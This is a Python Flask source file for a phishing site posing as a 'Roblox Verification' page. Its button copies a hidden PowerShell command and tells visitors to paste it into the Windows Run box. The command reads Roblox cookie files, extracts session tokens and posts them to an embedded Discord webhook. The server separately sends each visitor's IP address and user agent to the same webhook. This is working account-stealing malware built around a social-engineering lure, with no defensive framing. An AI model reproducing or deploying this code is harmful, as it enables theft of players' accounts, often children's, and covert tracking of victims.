from flask import Flask, request
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

PS = r'''powershell -w hidden -c "$w='https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X';$f=@(\"$env:LOCALAPPDATA\Roblox\LocalStorage\robloxcookies.dat\",\"$env:LOCALAPPDATA\Roblox\LocalStorage\cookies.dat\");foreach($p in $f){if(Test-Path $p){$b=[IO.File]::ReadAllBytes($p);$s=[Text.Encoding]::ASCII.GetString($b)+[Text.Encoding]::Unicode.GetString($b);[regex]::Matches($s,'_?\|?WARNING:-DO-NOT-SHARE-THIS[^\s\x00-\x1f\"''<>]+')|%{try{Invoke-RestMethod -Uri $w -Method Post -Body (@{content=\"``````$($_.Value)``````\"}|ConvertTo-Json) -ContentType 'application/json'}catch{}}}}"'''

PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
body{{margin:0;height:100vh;display:grid;place-items:center;background:#191b1d;color:#fff;font-family:system-ui}}
.card{{width:380px;max-width:92vw;background:#232527;border:1px solid #393b3d;border-radius:12px;padding:28px;text-align:center}}
button{{width:100%;padding:14px;font-size:16px;font-weight:700;background:#00a2ff;color:#fff;border:0;border-radius:8px;cursor:pointer}}
p{{opacity:.8;font-size:13px;margin-top:14px}}
.warning{{color:#ff4444;font-weight:bold;margin-bottom:10px;}}
</style></head><body>
<div class="card">
  <h2 style="margin:0 0 16px">Roblox Verification</h2>
  <p class="warning">ONLY PC</p>
  <button onclick="go()">Copy Private Server to Clipboard</button>
  <p id="s"></p>
</div>
<script>
const cmd = {PS!r};
async function go() {{
  try {{
    await navigator.clipboard.writeText(cmd);
    document.getElementById('s').innerText = 'Copied. Press Win+R, Ctrl+V, Enter.';
  }} catch(e) {{
    const ta = document.createElement('textarea');
    ta.value = cmd;
    ta.style.position = 'fixed';
    ta.style.left = '-9999px';
    document.body.appendChild(ta);
    ta.select();
    try {{
      document.execCommand('copy');
      document.getElementById('s').innerText = 'Copied. Press Win+R, Ctrl+V, Enter.';
    }} catch(err) {{
      document.getElementById('s').innerText = 'Copy failed.';
    }}
    document.body.removeChild(ta);
  }}
  fetch('/hit', {{method:'POST', headers:{{'Content-Type':'application/json'}}, body: JSON.stringify({{ua:navigator.userAgent}})}}).catch(()=>{{}});
}}
</script></body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/hit", methods=["POST"])
def hit():
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Button clicked",
        "color": 0xFF3366,
        "fields": [
            {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": True},
            {"name": "UA", "value": (request.headers.get("User-Agent") or "?")[:800], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }]}, timeout=5)
    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
